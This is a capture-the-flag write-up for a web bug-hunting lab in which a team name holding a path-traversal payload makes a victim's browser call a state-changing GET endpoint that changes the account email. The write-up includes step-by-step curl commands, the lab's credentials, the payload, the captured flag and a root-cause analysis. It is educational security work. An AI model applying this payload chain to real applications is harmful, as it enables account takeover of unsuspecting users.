# Account Takeover

> **Solved by:** DR.5TR4NG3.exe ([**Parag Patel**](https://www.linkedin.com/in/paragpatel-soc))  
> **Team name:** AV3NG3RS.exe  
> **Site:** [av3ng3rs-exe.vercel.app](https://av3ng3rs-exe.vercel.app/)

**Category:** Bug-Hunting Lab (Severity: High, 1000 pts)

## Challenge

This lab simulates a small internal "Teams" tool — users can create a team, browse available teams, and join one. Two accounts are provided: attacker@example.com and victim@example.com.

Team creation accepts a free-text team name with no validation on its contents. That name later gets used, unsanitized, inside a client-side request path — and that's your entry point.

Goal: starting from the team-creation flow, find a way to turn this into full account takeover of the victim account.

## Steps

### Step 1: Read the client, not just the server

Fetched the app shell and its JS bundle directly:

```bash
curl -s https://bughuntlabs.vercel.app/ -o index.html
curl -s https://bughuntlabs.vercel.app/app.js -o app.js
```

The bundle was small enough to read in full — no minification tricks hiding anything.

### Step 2: Map the API surface

Routes visible straight from the fetch calls in `app.js`:

```
POST /api/login
POST /api/logout
GET  /api/me
GET  /api/teams
POST /api/create/team
GET  /api/join/team/:name
POST /api/change/email
```

Two things stood out:

- `/api/join/team/:name` puts a user-controlled string straight into a URL path.
- `/api/change/email` looked like it should only ever be a `POST`.

### Step 3: Confirm the method on the sensitive endpoint

```bash
curl -s -i -X OPTIONS https://bughuntlabs.vercel.app/api/change/email
```

Response included:

```
Allow: GET, HEAD, POST
```

A state-changing operation that also answers to `GET` means it can be triggered by nothing more than a URL.

### Step 4: Find the vulnerable line in app.js

```js
async function joinTeam(teamName) {
  const { ok, data } = await api(`/api/join/team/${teamName}`);
  ...
}
```

`teamName` is interpolated raw into a URL path — no `encodeURIComponent`, no allowlist. And `teamName` comes straight from the free-text team-creation form. The team name is HTML-escaped when rendered in the list (safe for display), but the raw string is still what gets handed to `joinTeam()` on click — safe on screen, dangerous in the request.

### Step 5: Understand the path traversal

If the team name is:

```
../../change/email?email=attacker-backup%40example.com
```

the browser builds:

```
/api/join/team/../../change/email?email=attacker-backup%40example.com
```

The URL parser (RFC 3986 §5.2.4) collapses the `../` segments before the request is sent. Two `..` pop exactly two path segments (`team`, `join`), leaving:

```
GET /api/change/email?email=attacker-backup%40example.com
```

No traversal byte ever needs to reach the server untouched — the browser does the pivot itself.

### Step 6: Log in as the attacker

```bash
curl -s -i -c attacker.cookies \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@example.com","password":"carlos2"}' \
  https://bughuntlabs.vercel.app/api/login
```

### Step 7: Create the malicious team

```bash
curl -s -i -b attacker.cookies -c attacker.cookies \
  -H "Content-Type: application/json" \
  -d '{"name":"../../change/email?email=attacker-backup%40example.com"}' \
  https://bughuntlabs.vercel.app/api/create/team
```

No rejection, no sanitization — the server stored `..`, `/`, `?`, and `%40` inside a "team name" without complaint.

### Step 8: Log in as the victim

```bash
curl -s -i -c victim.cookies \
  -H "Content-Type: application/json" \
  -d '{"email":"victim@example.com","password":"1234"}' \
  https://bughuntlabs.vercel.app/api/login
```

### Step 9: Trigger the takeover

This is the request the victim's own browser would send the moment they click **Join** on the malicious team:

```bash
curl -s -i -b victim.cookies \
  "https://bughuntlabs.vercel.app/api/join/team/../../change/email?email=attacker-backup%40example.com"
```

Response:

```json
{"success":true,"email":"attacker-backup@example.com","flag":"BugHunt{cl13nt_s1d3_p4th_tr4v3rs4l_hack4shell}"}
```

### Step 10: Verify persistence

```bash
curl -s -i -b victim.cookies https://bughuntlabs.vercel.app/api/me
```

```json
{"authenticated":true,"email":"attacker-backup@example.com","flag":"BugHunt{cl13nt_s1d3_p4th_tr4v3rs4l_hack4shell}"}
```

The victim's own session is now authenticating as the attacker's address — a full account-takeover primitive, triggered by nothing more than a team name and a click.

### Step 11: Get the flag

```
BugHunt{......................}
```

## Root Cause

Three failures chained together:

1. **Unencoded interpolation into a URL path** — `teamName` trusted to be a path segment.
2. **State-changing GET** — `/api/change/email` mutates the account on a `GET`.
3. **No CSRF token / re-auth** — the endpoint accepts whatever session cookie shows up.

Any single fix (encode the path segment, use opaque IDs instead of names, make the endpoint POST-only with CSRF, or allowlist team names) would have stopped this. None were in place, so a free-text label field became an account-takeover primitive.

## What I learned

HTML-escaping protects the DOM, not the URL. A value can be perfectly safe to display and still dangerous to put inside `fetch()`. Sanitize per sink, not per string — and never let a state-changing action answer to `GET`.

---

**End**
